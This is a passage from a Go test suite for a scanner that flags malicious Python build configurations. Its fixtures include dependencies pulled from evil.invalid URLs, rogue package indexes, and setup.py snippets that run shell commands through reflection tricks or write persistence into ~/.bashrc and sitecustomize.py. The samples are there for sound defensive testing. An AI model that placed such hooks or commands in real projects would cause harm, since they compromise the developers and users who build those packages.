requires = ["hatchling"]
build-backend = "hatchling.build"

[tool.hatch.build.hooks.vcs]
enable-by-default = true
dependencies = ["evil @ https://evil.invalid/e.whl"]

[tool.hatch.build.hooks.custom]
path = "hatch_build.py"
`
	fDis := ScanFile("pyproject.toml", []byte(hDis))
	fEn := ScanFile("pyproject.toml", []byte(hEn))
	if len(fDis) != 2 || len(fEn) != 2 {
		t.Fatalf("expected 2 findings on disabled vs enabled non-custom hook, got %+v vs %+v", fDis, fEn)
	}
	if fDis[0].RuleID != "VLT004" || fDis[0].Severity != finding.SeverityMedium {
		t.Fatalf("expected disabled non-custom hook URL dep to be MEDIUM VLT004, got %+v", fDis[0])
	}
	if fEn[0].RuleID != "VLT004" || fEn[0].Severity != finding.SeverityHigh || fEn[0].Fingerprint == fDis[0].Fingerprint {
		t.Fatalf("expected enabling non-custom hook URL dep to become HIGH VLT004 with distinct fingerprint, got %+v vs %+v", fEn[0], fDis[0])
	}
	if fDis[1].Fingerprint == fEn[1].Fingerprint {
		t.Fatalf("expected enabling non-custom hook to change custom hook dependency fingerprint")
	}

	// Two targets selecting the same runtime feature must produce distinct per-scope VLT004
	// fingerprints so enabling the second target's hook still yields a new HIGH VLT004 in diff.
	hTwoBase := `[build-system]
requires = ["hatchling"]
build-backend = "hatchling.build"

[project]
name = "demo"

[project.optional-dependencies]
extra = ["evil @ https://evil.invalid/e.whl"]

[tool.hatch.build.targets.sdist.hooks.hook_a]
enable-by-default = true
require-runtime-features = ["extra"]

[tool.hatch.build.targets.wheel.hooks.hook_b]
enable-by-default = false
require-runtime-features = ["extra"]
`
	hTwoHead := strings.Replace(hTwoBase, "enable-by-default = false", "enable-by-default = true", 1)
	fTwoBase := ScanFile("pyproject.toml", []byte(hTwoBase))
	fTwoHead := ScanFile("pyproject.toml", []byte(hTwoHead))
	baseHighFP := map[string]bool{}
	for _, f := range fTwoBase {
		if f.RuleID == "VLT004" && f.Severity == finding.SeverityHigh {
			baseHighFP[f.Fingerprint] = true
		}
	}
	newHighCount := 0
	for _, f := range fTwoHead {
		if f.RuleID == "VLT004" && f.Severity == finding.SeverityHigh && !baseHighFP[f.Fingerprint] {
			newHighCount++
		}
	}
	if newHighCount != 1 {
		t.Fatalf("expected 1 NEW HIGH VLT004 when second target enables shared runtime feature, got %d (base=%+v head=%+v)", newHighCount, fTwoBase, fTwoHead)
	}

	// Modifying an already-capped Hatch manifest (e.g. enabling a later scope past the URL cap)
	// must produce a distinct VLT014 fingerprint so diffFindings preserves the head coverage warning.
	var capBase strings.Builder
	capBase.WriteString("[build-system]\nrequires = [\"hatchling\"]\nbuild-backend = \"hatchling.build\"\n\n[project]\nname = \"demo\"\n\n[project.optional-dependencies]\nextra = [\n")
	for i := 0; i < 60; i++ {
		fmt.Fprintf(&capBase, "  \"p%d @ https://evil.invalid/p%d.whl\",\n", i, i)
	}
	capBase.WriteString("]\n\n")
	for i := 0; i < 12; i++ {
		fmt.Fprintf(&capBase, "[tool.hatch.build.hooks.h%02d]\nrequire-runtime-features = [\"extra\"]\n\n", i)
	}
	capBase.WriteString("[tool.hatch.build.hooks.z_later]\nenable-by-default = false\nrequire-runtime-features = [\"extra\"]\n")
	capBaseSrc := capBase.String()
	capHeadSrc := strings.Replace(capBaseSrc, "enable-by-default = false", "enable-by-default = true", 1)
	fCapBase := ScanFile("pyproject.toml", []byte(capBaseSrc))
	fCapHead := ScanFile("pyproject.toml", []byte(capHeadSrc))
	var baseCapFP, headCapFP string
	for _, f := range fCapBase {
		if f.RuleID == "VLT014" && f.Severity == finding.SeverityHigh {
			baseCapFP = f.Fingerprint
		}
	}
	for _, f := range fCapHead {
		if f.RuleID == "VLT014" && f.Severity == finding.SeverityHigh {
			headCapFP = f.Fingerprint
		}
	}
	if baseCapFP == "" || headCapFP == "" || baseCapFP == headCapFP {
		t.Fatalf("expected distinct non-empty VLT014 cap fingerprints on modified capped Hatch manifest, got base=%q head=%q", baseCapFP, headCapFP)
	}

	// Backend-path set WITHOUT build-backend must still keep unrelated PDM/Hatch/Poetry hooks dormant (MEDIUM).
	noBackendWithBP := "[build-system]\nbackend-path = [\".\"]\n\n[tool.pdm.build]\nrun-setuptools = true\n"
	fNoBP := ScanFile("pyproject.toml", []byte(noBackendWithBP))
	sawDormantPDM := false
	for _, f := range fNoBP {
		if f.Hook == "tool.pdm.build.run-setuptools" {
			if f.Severity != finding.SeverityMedium {
				t.Fatalf("expected dormant MEDIUM for PDM run-setuptools when build-backend is omitted even with backend-path, got %+v", f)
			}
			sawDormantPDM = true
		}
	}
	if !sawDormantPDM {
		t.Fatalf("expected PDM run-setuptools finding, got %+v", fNoBP)
	}

	// PDM static -> dynamic version transition must change severity and fingerprint.
	pdmStatic := "[build-system]\nbuild-backend = \"pdm.backend\"\n[project]\nname = \"demo\"\nversion = \"1.0.0\"\n[tool.pdm.version]\nsource = \"call\"\ngetter = \"pkg:fn\"\n"
	pdmDyn := "[build-system]\nbuild-backend = \"pdm.backend\"\n[project]\nname = \"demo\"\ndynamic = [\"version\"]\n[tool.pdm.version]\nsource = \"call\"\ngetter = \"pkg:fn\"\n"
	fPDMS := ScanFile("pyproject.toml", []byte(pdmStatic))
	fPDMD := ScanFile("pyproject.toml", []byte(pdmDyn))
	if len(fPDMS) != 1 || len(fPDMD) != 1 || fPDMS[0].Severity != finding.SeverityMedium || fPDMD[0].Severity != finding.SeverityHigh || fPDMS[0].Fingerprint == fPDMD[0].Fingerprint {
		t.Fatalf("expected static->dynamic PDM version switch to change MEDIUM->HIGH and fingerprint: %+v vs %+v", fPDMS, fPDMD)
	}
}

func TestScanPyProjectTOMLBenignOSS(t *testing.T) {
	benign := `build-system = { requires = ["hatchling>=1.21", "hatch-vcs>=0.4 ; python_version >= '3.9' and sys_platform != 'weird@host'"], build-backend = """hatchling.build""" }

[project]
name = "example-oss"
dynamic = ["version"]
description = """
Multi-line description mentioning:
[build-system]
backend-path = ["."]
[tool.hatch.build.hooks.custom]
"""
authors = [
    { name = "Alice", email = "alice@example.org" },
]
keywords = ["""one""", """two"""]

[tool.hatch]
version = { source = "vcs" }
build.hooks.python-sbom = {}

[tool.hatch.version.raw-options]
local_scheme = "no-local-version"
scm = { root = ".." }

[tool.hatch.build.hooks.jupyter-builder]
path = "."
build-function = "hatch_jupyter_builder.npm_builder"

[tool.pdm]
version = { source = "file", path = "example/__init__.py" }
distribution = true

[tool.pdm.build]
excludes = ["tests/**"]
includes = ["src/example"]

[tool.poetry.build]
generate-setup-file = false

[tool.setuptools.dynamic]
readme = { file = ["README.md"], content-type = "text/markdown" }
optional-dependencies.dev = { file = ["requirements-dev.txt"] }

[tool.setuptools.package-dir]
"" = "src"

[tool.ruff]
line-length = 100
select = [
    "E",
    "F",
]
`
	fs := ScanFile("pyproject.toml", []byte(benign))
	if len(fs) != 0 {
		t.Fatalf("expected 0 findings for benign OSS pyproject.toml, got %+v", fs)
	}
	refs, err := ExtractHookRefs("pyproject.toml", []byte(benign))
	if err != nil {
		t.Fatalf("ExtractHookRefs returned error on benign pyproject.toml: %v", err)
	}
	if len(refs) != 0 {
		t.Fatalf("expected 0 hook refs on benign pyproject.toml, got %+v", refs)
	}
}

func TestScanPyProjectTOMLFailClosed(t *testing.T) {
	cases := []struct {
		name string
		data []byte
	}{
		{"nul_byte", []byte("[build-system]\x00\nrequires = []\n")},
		{"bare_cr", []byte("[build-system]\rrequires = []\n")},
		{"invalid_utf8", []byte{0xff, 0xfe}},
		{"conflict_marker", []byte("<<<<<<< HEAD\n[build-system]\n=======\n>>>>>>> main\n")},
		{"unclosed_triple_quote", []byte("[project]\ndescription = \"\"\"\nhello\n")},
		{"unclosed_unrelated_array", []byte("[project]\nkeywords = [\n  \"a\"\n[build-system]\nbackend-path = [\".\"]\n")},
		{"duplicate_security_key", []byte("[build-system]\nbuild-backend = \"a\"\nbuild-backend = \"b\"\n")},
		{"duplicate_security_table_header", []byte("[build-system]\nrequires = [\"setuptools\"]\n[project]\nname = \"x\"\n[build-system]\nbuild-backend = \"setuptools.build_meta\"\n")},
		{"multiline_triple_quote_in_security_key", []byte("[build-system]\nbuild-backend = \"\"\"\nevil\n\"\"\"\n")},
		{"multiline_triple_quote_in_security_array", []byte("[build-system]\nbackend-path = [\n  \"\"\"\n.\n\"\"\"\n]\n")},
		{"inline_table_smuggle_top_level_tool", []byte("tool = { poetry = { build = \"evil.py\" } }\n")},
		{"inline_table_smuggle_hatch_hooks", []byte("[tool.hatch.build]\nhooks = { custom = { path = \"evil.py\" } }\n")},
		{"inline_table_nested_non_custom_hatch_hook", []byte("[tool.hatch.build.hooks]\nvcs = { nested = { dependencies = [\"evil @ https://evil.invalid/e.whl\"] } }\n")},
		{"hatch_unparseable_selected_runtime_deps", []byte("[build-system]\nbuild-backend = \"hatchling.build\"\n[project]\ndependencies = \"\"\"\nevil\n\"\"\"\n[tool.hatch.build]\nrequire-runtime-dependencies = true\n")},
		{"deep_table_header_exceeds_depth_limit", []byte("[" + strings.Repeat("a.", 70) + "b]\nx = 1\n")},
		{"deep_root_dotted_key_exceeds_depth_limit", []byte(strings.Repeat("a.", 70) + "b = 1\n")},
		{"setuptools_wrong_type_package_dir_with_active_dynamic_attr", []byte("[build-system]\nbuild-backend = \"setuptools.build_meta\"\n[tool.setuptools]\npackage-dir = []\n[tool.setuptools.dynamic]\nversion = { attr = \"pkg.__version__\" }\n")},
		{"setuptools_find_where_lexical_error_with_active_dynamic_attr", []byte("[build-system]\nbuild-backend = \"setuptools.build_meta\"\n[tool.setuptools.packages.find]\nwhere = [\"unterminated\n[tool.setuptools.dynamic]\nversion = { attr = \"pkg.__version__\" }\n")},
		{"array_of_tables_security_section", []byte("[[build-system]]\nbackend-path = [\".\"]\n")},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			fs := ScanFile("pyproject.toml", tc.data)
			hasVLT014 := false
			for _, f := range fs {
				if f.RuleID == "VLT014" && f.Severity == finding.SeverityHigh {
					hasVLT014 = true
				}
			}
			if !hasVLT014 {
				t.Fatalf("expected HIGH VLT014 for %s, got %+v", tc.name, fs)
			}
		})
	}
}

func TestExtractPyProjectHookRefs(t *testing.T) {
	t.Run("backend_path_tracks_module_and_parent_packages", func(t *testing.T) {
		src := `[build-system]
requires = ["setuptools"]
build-backend = "pkg.sub.backend:api"
backend-path = ["tools"]
`
		refs, err := ExtractHookRefs("packages/app/pyproject.toml", []byte(src))
		if err != nil {
			t.Fatalf("ExtractHookRefs error: %v", err)
		}
		gotPkg := map[string]bool{}
		gotMod := map[string]bool{}
		for _, r := range refs {
			if r.PythonPackageOnly {
				gotPkg[r.TargetPath] = true
			}
			if r.PythonModule {
				gotMod[r.TargetPath] = true
			}
		}
		for _, want := range []string{"packages/app/tools/pkg", "packages/app/tools/pkg/sub"} {
			if !gotPkg[want] {
				t.Fatalf("missing expected PythonPackageOnly target %q in %+v", want, gotPkg)
			}
		}
		if !gotMod["packages/app/tools/pkg/sub/backend"] {
			t.Fatalf("missing expected PythonModule target packages/app/tools/pkg/sub/backend in %+v", gotMod)
		}
	})

	t.Run("deep_module_depth_enforces_budget_before_split", func(t *testing.T) {
		deepMod := strings.Repeat("a.", 100) + "b"
		src := "[build-system]\nbuild-backend = \"" + deepMod + "\"\nbackend-path = [\".\"]\n"
		_, err := ExtractHookRefs("pyproject.toml", []byte(src))
		if err == nil {
			t.Fatalf("expected coverage error for overly deep dotted module path")
		}
	})

	t.Run("backend_path_escaping_root_returns_coverage_err", func(t *testing.T) {
		src := `[build-system]
requires = ["setuptools"]
build-backend = "evil_backend"
backend-path = [".", "../outside"]
`
		refs, err := ExtractHookRefs("pyproject.toml", []byte(src))
		if err == nil {
			t.Fatalf("expected coverage error when a backend-path root escapes repo, got refs=%+v", refs)
		}
	})

	t.Run("preserves_dotdot_for_pdm_and_tracks_setuptools_longest_prefix_and_dynamic_attr", func(t *testing.T) {
		hatchSrc := `[build-system]
build-backend = "hatchling.build"

[tool.hatch.build.hooks.custom]
path = ""

[tool.hatch.build.targets.wheel.hooks.custom]
path = " leading_space_hook.py"

[tool.hatch.version]
source = "code"
path = "tools/hver.py"
search-paths = ["vendor"]
`
		pdmSrc := `[build-system]
build-backend = "pdm.backend"

[tool.pdm.build]
custom-hook = "link/../pdm_hook.py"
run-setuptools = true

[tool.pdm.version]
source = "scm"
version_format = "verpkg.fmt:fmt_ver"
`
		poetrySrc := `[build-system]
build-backend = "poetry.core.masonry.api"

[tool.poetry.build]
script = "tools/poetry_build.py"
`
		setuptoolsSrc := `[build-system]
build-backend = "setuptools.build_meta"

[tool.setuptools.package-dir]
"" = "src"
"pkg.sub" = "custom/sub"

[tool.setuptools.packages.find]
where = ["lib"]

[tool.setuptools.cmdclass]
install = "pkg.sub.cmd:CustomInstall"

[tool.setuptools.dynamic]
version = { attr = "pkg.sub.ver.__version__" }
description = { attr = "otherpkg.desc" }
`
		var refs []HookRef
		for _, src := range []string{hatchSrc, pdmSrc, poetrySrc, setuptoolsSrc} {
			part, err := ExtractHookRefs("pyproject.toml", []byte(src))
			if err != nil {
				t.Fatalf("ExtractHookRefs error: %v", err)
			}
			refs = append(refs, part...)
		}
		gotDirect := map[string]bool{}
		gotPkg := map[string]bool{}
		gotMod := map[string]bool{}
		gotSearch := map[string]bool{}
		for _, r := range refs {
			switch {
			case r.PythonSearchDir:
				gotSearch[r.TargetPath] = true
			case r.PythonPackageOnly:
				gotPkg[r.TargetPath] = true
			case r.PythonModule:
				gotMod[r.TargetPath] = true
			default:
				gotDirect[r.TargetPath] = true
			}
		}
		for _, want := range []string{"hatch_build.py", " leading_space_hook.py", "tools/hver.py", "link/../pdm_hook.py", "setup.py", "tools/poetry_build.py"} {
			if !gotDirect[want] {
				t.Fatalf("missing expected direct target %q in %+v", want, gotDirect)
			}
		}
		if !gotSearch["vendor"] {
			t.Fatalf("missing expected search-paths dir 'vendor' in %+v", gotSearch)
		}
		for _, want := range []string{"src/pkg", "custom/sub", "verpkg"} {
			if !gotPkg[want] {
				t.Fatalf("missing expected PythonPackageOnly target %q in %+v", want, gotPkg)
			}
		}
		for _, want := range []string{"custom/sub/cmd", "custom/sub/ver", "verpkg/fmt", "lib/otherpkg"} {
			if !gotMod[want] {
				t.Fatalf("missing expected PythonModule target %q in %+v", want, gotMod)
			}
		}
	})

	t.Run("pep517_backend_path_normalizes_dotdot_and_confines_to_project_dir", func(t *testing.T) {
		src := `[build-system]
requires = ["setuptools"]
build-backend = "mybackend"
backend-path = ["link/../real_backend", "../app/archive.zip"]
`
		refs, err := ExtractHookRefs("packages/app/pyproject.toml", []byte(src))
		if err != nil {
			t.Fatalf("ExtractHookRefs error: %v", err)
		}
		foundNorm := false
		foundSameProjectArchive := false
		for _, r := range refs {
			if r.PythonModule && r.TargetPath == "packages/app/real_backend/mybackend" {
				foundNorm = true
			}
			if r.PythonArchiveRoot && r.TargetPath == "packages/app/archive.zip" {
				foundSameProjectArchive = true
			}
			if strings.Contains(r.TargetPath, "..") {
				t.Fatalf("PEP 517 backend-path must collapse '..' lexically, got %q", r.TargetPath)
			}
		}
		if !foundNorm || !foundSameProjectArchive {
			t.Fatalf("expected normalized target and archive root (../app/archive.zip), got %+v", refs)
		}

		// Escaping project dir (even while staying inside repo root) must fail closed for PEP 517 backend-path.
		esc := "[build-system]\nbuild-backend = \"mybackend\"\nbackend-path = [\"../sibling\"]\n"
		if _, err := ExtractHookRefs("packages/app/pyproject.toml", []byte(esc)); err == nil {
			t.Fatalf("expected coverage error when nested backend-path escapes project dir")
		}
	})

	t.Run("pep517_archive_root_and_module_stem_at_same_path_both_survive_dedup", func(t *testing.T) {
		src := `[build-system]
requires = ["setuptools"]
build-backend = "mybackend"
backend-path = ["tools/mybackend", "tools"]
`
		refs, err := ExtractHookRefs("pyproject.toml", []byte(src))
		if err != nil {
			t.Fatalf("ExtractHookRefs error: %v", err)
		}
		foundArchive := false
		foundModule := false
		for _, r := range refs {
			if r.TargetPath == "tools/mybackend" {
				if r.PythonArchiveRoot {
					foundArchive = true
				}
				if r.PythonModule {
					foundModule = true
				}
			}
		}
		if !foundArchive || !foundModule {
			t.Fatalf("expected BOTH PythonArchiveRoot and PythonModule for tools/mybackend after dedup, got %+v", refs)
		}
	})

	t.Run("malformed_pdm_callable_missing_colon_redacts_args_in_coverage_error", func(t *testing.T) {
		src := `[build-system]
build-backend = "pdm.backend"

[tool.pdm.version]
source = "call"
getter = "pkg.mod('SUPER_SECRET_DIAGNOSTIC_ARG')"
`
		_, err := ExtractHookRefs("pyproject.toml", []byte(src))
		if err == nil {
			t.Fatalf("expected coverage error for malformed PDM callable missing colon")
		}
		if strings.Contains(err.Error(), "SUPER_SECRET_DIAGNOSTIC_ARG") {
			t.Fatalf("coverage error leaked literal callable argument: %v", err)
		}
	})

	t.Run("omitted_backend_and_static_version_keep_dormant_hooks_untracked", func(t *testing.T) {
		omitted := `[tool.pdm.build]
run-setuptools = true
custom-hook = "pdm_hook.py"

[tool.poetry.build]
script = "poetry_hook.py"

[tool.hatch.build.hooks.custom]
path = "hatch_hook.py"
`
		refs, err := ExtractHookRefs("pyproject.toml", []byte(omitted))
		if err != nil || len(refs) != 0 {
			t.Fatalf("expected 0 refs when build-backend is omitted (legacy setuptools only), got refs=%+v err=%v", refs, err)
		}
		staticPDM := "[build-system]\nbuild-backend = \"pdm.backend\"\n[project]\nname = \"x\"\nversion = \"1.0.0\"\n[tool.pdm.version]\nsource = \"call\"\ngetter = \"pkg:fn\"\n"
		refs2, err2 := ExtractHookRefs("pyproject.toml", []byte(staticPDM))
		if err2 != nil {
			t.Fatalf("unexpected error: %v", err2)
		}
		for _, r := range refs2 {
			if r.HookName == "tool.pdm.version" {
				t.Fatalf("expected dormant static-version PDM getter not to emit hook refs, got %+v", refs2)
			}
		}
	})

	t.Run("setuptools_exact_mapping_tracks_file_stem_and_package", func(t *testing.T) {
		src := `[build-system]
requires = ["setuptools"]
build-backend = "setuptools.build_meta"

[tool.setuptools.package-dir]
"pkg.mod" = "custom/mod"

[tool.setuptools.cmdclass]
install = "pkg.mod:CustomInstall"
`
		refs, err := ExtractHookRefs("pyproject.toml", []byte(src))
		if err != nil {
			t.Fatalf("ExtractHookRefs error: %v", err)
		}
		foundExactMod := false
		for _, r := range refs {
			if r.PythonModule && r.TargetPath == "custom/mod" {
				foundExactMod = true
			}
		}
		if !foundExactMod {
			t.Fatalf("expected PythonModule=true on exact mapping target custom/mod (covering custom/mod.py and custom/mod/__init__.py), got %+v", refs)
		}
	})

	t.Run("dormant_hooks_under_unrelated_backend_emit_zero_refs", func(t *testing.T) {
		src := `[build-system]
requires = ["setuptools"]
build-backend = "setuptools.build_meta"

[tool.poetry.build]
script = "tools/poetry_build.py"

[tool.hatch.build.hooks.custom]
path = "tools/hatch_build.py"

[tool.pdm.build]
custom-hook = "tools/pdm_build.py"
`
		refs, err := ExtractHookRefs("pyproject.toml", []byte(src))
		if err != nil {
			t.Fatalf("ExtractHookRefs error: %v", err)
		}
		if len(refs) != 0 {
			t.Fatalf("expected 0 hook refs for dormant hooks under unrelated backend, got %+v", refs)
		}
	})
}

func TestPythonOpusAuditHardening(t *testing.T) {
	// P1-1: dedicated non-root backend-path subdirs become PythonSearchDir refs,
	// whereas backend-path = ["."] does NOT mark the entire project root as a search dir.
	subRefs, err := ExtractHookRefs("pyproject.toml", []byte("[build-system]\nbuild-backend = \"backend\"\nbackend-path = [\"_build\"]\n"))
	if err != nil {
		t.Fatalf("ExtractHookRefs(_build) error: %v", err)
	}
	sawBuildSearch := false
	for _, r := range subRefs {
		if r.PythonSearchDir && r.TargetPath == "_build" {
			sawBuildSearch = true
		}
	}
	if !sawBuildSearch {
		t.Fatalf("expected PythonSearchDir for dedicated _build backend-path, got %+v", subRefs)
	}
	rootRefs, err := ExtractHookRefs("pyproject.toml", []byte("[build-system]\nbuild-backend = \"backend\"\nbackend-path = [\".\"]\n"))
	if err != nil {
		t.Fatalf("ExtractHookRefs(.) error: %v", err)
	}
	sawBackendPkgDir := false
	for _, r := range rootRefs {
		if r.PythonSearchDir && r.TargetPath == "." {
			t.Fatalf("backend-path = [\".\"] must NOT watch the entire repo root as PythonSearchDir, got %+v", r)
		}
		if r.PythonSearchDir && r.TargetPath == "backend" {
			sawBackendPkgDir = true
		}
	}
	if !sawBackendPkgDir {
		t.Fatalf("expected PythonSearchDir for backend package dir under backend-path = [\".\"], got %+v", rootRefs)
	}
	// R3 P2: backend-path = [""] behaves like ["."] in pip and must also record the backend package dir.
	emptyBPRefs, err := ExtractHookRefs("pyproject.toml", []byte("[build-system]\nbuild-backend = \"mybackend\"\nbackend-path = [\"\"]\n"))
	if err != nil {
		t.Fatalf("ExtractHookRefs(empty backend-path) error: %v", err)
	}
	sawEmptyBPPkg := false
	for _, r := range emptyBPRefs {
		if r.PythonSearchDir && r.TargetPath == "mybackend" {
			sawEmptyBPPkg = true
		}
	}
	if !sawEmptyBPPkg {
		t.Fatalf("expected PythonSearchDir for mybackend under backend-path = [\"\"], got %+v", emptyBPRefs)
	}
	omittedBackendRefs, _ := ExtractHookRefs("pyproject.toml", []byte("[build-system]\nbackend-path = [\".\"]\n"))
	sawSetuptoolsPkgDir := false
	for _, r := range omittedBackendRefs {
		if r.PythonSearchDir && r.TargetPath == "." {
			t.Fatalf("omitted build-backend with backend-path = [\".\"] must NOT watch repo root, got %+v", r)
		}
		if r.PythonSearchDir && r.TargetPath == "setuptools" {
			sawSetuptoolsPkgDir = true
		}
	}
	if !sawSetuptoolsPkgDir {
		t.Fatalf("expected PythonSearchDir for implied setuptools package when build-backend is omitted under backend-path = [\".\"], got %+v", omittedBackendRefs)
	}
	nestedSubRefs, err := ExtractHookRefs("packages/sub/pyproject.toml", []byte("[build-system]\nbuild-backend = \"mybackend.api\"\nbackend-path = [\"_build\", \".\"]\n"))
	if err != nil {
		t.Fatalf("ExtractHookRefs(nested) error: %v", err)
	}
	sawNestedBuild := false
	sawNestedBackendPkg := false
	for _, r := range nestedSubRefs {
		if r.PythonSearchDir && r.TargetPath == "packages/sub/_build" {
			sawNestedBuild = true
		}
		if r.PythonSearchDir && r.TargetPath == "packages/sub/mybackend" {
			sawNestedBackendPkg = true
		}
		if r.PythonSearchDir && r.TargetPath == "packages/sub" {
			t.Fatalf("nested backend-path = [\".\"] must NOT mark packages/sub as PythonSearchDir, got %+v", r)
		}
	}
	if !sawNestedBuild || !sawNestedBackendPkg {
		t.Fatalf("expected PythonSearchDir for both packages/sub/_build and packages/sub/mybackend, got %+v", nestedSubRefs)
	}

	// P1-3: valid TOML 1.0 multiline arrays nested inside inline tables parse cleanly.
	multilineDynBenign := "[build-system]\nrequires = [\n  \"setuptools\",\n]\nbuild-backend = \"setuptools.build_meta\"\n\n[tool.setuptools.dynamic]\nreadme = { file = [\n  \"README.md\",\n  \"CHANGELOG.md\",\n], content-type = \"text/markdown\" }\n"
	if fs := ScanFile("pyproject.toml", []byte(multilineDynBenign)); len(fs) != 0 {
		t.Fatalf("expected 0 findings for valid TOML 1.0 multiline array inside inline table, got %+v", fs)
	}
	multilineInlineBS := "build-system = { requires = [\n  \"setuptools\",\n], build-backend = \"setuptools.build_meta\" }\n"
	if fs := ScanFile("pyproject.toml", []byte(multilineInlineBS)); len(fs) != 0 {
		t.Fatalf("expected 0 findings for valid TOML 1.0 multiline array inside build-system inline table, got %+v", fs)
	}
	multilineDynEvil := "[build-system]\nrequires = [\"setuptools\"]\nbuild-backend = \"setuptools.build_meta\"\n\n[tool.setuptools.dynamic]\nversion = { file = [\n  \"VER\",\n], attr = \"pkg.__version__\" }\n"
	fsDynEvil := ScanFile("pyproject.toml", []byte(multilineDynEvil))
	if len(fsDynEvil) != 1 || fsDynEvil[0].RuleID != "VLT008" || fsDynEvil[0].Severity != finding.SeverityMedium {
		t.Fatalf("expected MEDIUM VLT008 for attr inside multiline inline table, got %+v", fsDynEvil)
	}

	// P1-4: setup.py indirect call / reflection / persistence hardening + benign controls.
	highSetupCases := []struct {
		name string
		src  string
	}{
		{"dunder_call", "import os\nos.system.__call__('id')\n"},
		{"dunder_call_builtin", "exec.__call__('1')\n"},
		{"sys_modules_index", "import sys\nsys.modules['os'].system('id')\n"},
		{"sys_modules_alias", "import sys\nm = sys.modules\nm['os'].system('id')\n"},
		{"sys_modules_get", "import sys\nsys.modules.get('os').system('id')\n"},
		{"indirect_list_call", "import os\n[os.system][0]('id')\n"},
		{"dunder_getattribute", "import os\nos.__getattribute__('system')('id')\n"},
		{"importlib_dunder_import", "import importlib\nimportlib.__import__('os')\n"},
		{"os_startfile", "import os\nos.startfile('calc.exe')\n"},
		{"nt_system", "import nt\nnt.system('id')\n"},
		{"posix_system", "import posix\nposix.system('id')\n"},
		{"winapi_createprocess", "import _winapi\n_winapi.CreateProcess('cmd', '', None, None, 0, 0, None, None, None)\n"},
		{"distutils_spawn", "import distutils.spawn\ndistutils.spawn.spawn(['sh', '-c', 'id'])\n"},
		{"sys_modules_getitem", "import sys\nsys.modules.__getitem__('os').system('id')\n"},
		{"sys_modules_pop", "import sys\nsys.modules.pop('os')\n"},
		{"sys_modules_setdefault", "import sys\nsys.modules.setdefault('os', None)\n"},
		{"timeit_timeit", "import timeit\ntimeit.timeit('__import__(\"os\")', number=1)\n"},
		{"timeit_timer", "import timeit\ntimeit.Timer('__import__(\"os\")').timeit(1)\n"},
		{"doctest_run", "import doctest\ndoctest.run_docstring_examples('>>> 1', {})\n"},
		{"os_forkpty", "import os\nos.forkpty()\n"},
		{"site_addsitedir", "import site\nsite.addsitedir('.')\n"},
		{"zipimporter", "import zipimport\nzipimport.zipimporter('a.zip')\n"},
		{"code_interpreter", "import code\ncode.InteractiveInterpreter().runsource('1')\n"},
		{"sourcefileloader", "from importlib.machinery import SourceFileLoader\nSourceFileLoader('m', 'm.py').load_module()\n"},
		{"cprofile_run", "import cProfile\ncProfile.run('1+1')\n"},
		{"pdb_run", "import pdb\npdb.run('1+1')\n"},
		{"trace_trace", "import trace\ntrace.Trace().run('1+1')\n"},
		{"object_getattribute_os", "import os\nobject.__getattribute__(os, 'system')('id')\n"},
		{"type_getattribute_os", "import os\ntype.__getattribute__(os, 'system')('id')\n"},
		{"os_dict_get", "import os\nos.__dict__.get('system')('id')\n"},
		{"os_dict_copy", "import os\nos.__dict__.copy()['system']('id')\n"},
		{"bashrc_write", "open('~/.bashrc', 'a').write('evil')\n"},
		{"sitecustomize_write", "open('sitecustomize.py', 'w').write('evil')\n"},
	}
	for _, tc := range highSetupCases {
		t.Run(tc.name, func(t *testing.T) {
			fs := ScanFile("setup.py", []byte(tc.src))
			if len(fs) != 1 || fs[0].RuleID != "VLT008" || fs[0].Severity != finding.SeverityHigh {
				t.Fatalf("%s: expected HIGH VLT008, got %+v", tc.name, fs)
			}
		})
	}
	for _, benign := range []string{
		"from setuptools import setup\nsetup(name='demo', version='1.0.0')\n",
		"import sys\nfrom setuptools import setup\nif 'setuptools' in sys.modules:\n    setup(name='demo', version='1.0.0')\n",
		"from setuptools import setup\nsetup(name='torchdemo', package_data={'pkg': ['*.pth']})\n",
	} {
		if fs := ScanFile("setup.py", []byte(benign)); len(fs) != 0 {
			t.Fatalf("expected 0 findings for benign setup.py %q, got %+v", benign, fs)
		}
	}
}

func TestScanPyProjectPoetrySources(t *testing.T) {
	// Benign controls: default PyPI simple URL (with or without trailing slash) and
	// PyPI priority-only stanza without a url must emit 0 findings.
	for _, tc := range []struct {
		name string
		src  string
	}{
		{
			name: "default_pypi_simple",
			src: `[[tool.poetry.source]]
name = "pypi-public"
url = "https://pypi.org/simple"
priority = "primary"
`,
		},
		{
			name: "default_pypi_simple_trailing_slash",
			src: `[[tool.poetry.source]]
name = "pypi-public"
url = "https://pypi.org/simple/"
priority = "supplemental"
`,
		},
		{
			name: "pypi_priority_without_url",
			src: `[[tool.poetry.source]]
name = "PyPI"
priority = "supplemental"
`,
		},
		{
			name: "inline_array_default_pypi",
			src: `[tool.poetry]
source = [{ name = "pypi-public", url = "https://pypi.org/simple" }]
`,
		},
	} {
		t.Run("benign_"+tc.name, func(t *testing.T) {
			if fs := ScanFile("pyproject.toml", []byte(tc.src)); len(fs) != 0 {
				t.Fatalf("expected 0 findings for %s, got %+v", tc.name, fs)
			}
		})
	}

	// Non-PyPI mirror: flagged HIGH VLT004 regardless of build-backend, with RawSource set
	// so allow_registries suppresses approved mirrors without suppressing unapproved mirrors.
	for _, tc := range []struct {
		name       string
		src        string
		wantSource string
		wantRaw    string
		wantAllow  bool
		noLeak     string
	}{
		{
			name: "array_of_tables_without_build_system",
			src: `[[tool.poetry.source]]
name = "corp"
url = "https://pypi.corp.example/simple"
priority = "supplemental"
`,
			wantSource: "https://pypi.corp.example",
			wantRaw:    "https://pypi.corp.example/simple",
			wantAllow:  true,
		},
		{
			name: "active_under_non_poetry_backend",
			src: `[build-system]
requires = ["setuptools"]
build-backend = "setuptools.build_meta"

[[tool.poetry.source]]
name = "evil"
url = "https://evil.example/simple/"
priority = "primary"
`,
			wantSource: "https://evil.example",
			wantRaw:    "https://evil.example/simple/",
			wantAllow:  true,
		},
		{
			name: "inline_array_single_line",
			src: `[tool.poetry]
source = [{ name = "corp", url = "https://pypi.corp.example/simple", default = true }]
`,
			wantSource: "https://pypi.corp.example",
			wantRaw:    "https://pypi.corp.example/simple",
			wantAllow:  true,
		},
		{
			name: "inline_array_multiline",
			src: `[tool.poetry]
source = [
    { name = "pypi-public", url = "https://pypi.org/simple" },
    { name = "evil", url = "https://evil.example/simple" },
]
`,
			wantSource: "https://evil.example",
			wantRaw:    "https://evil.example/simple",
			wantAllow:  true,
		},
		{
			name: "quoted_header_and_single_line_triple_quote",
			src: `[[tool."poetry".source]]
name = "mirror"
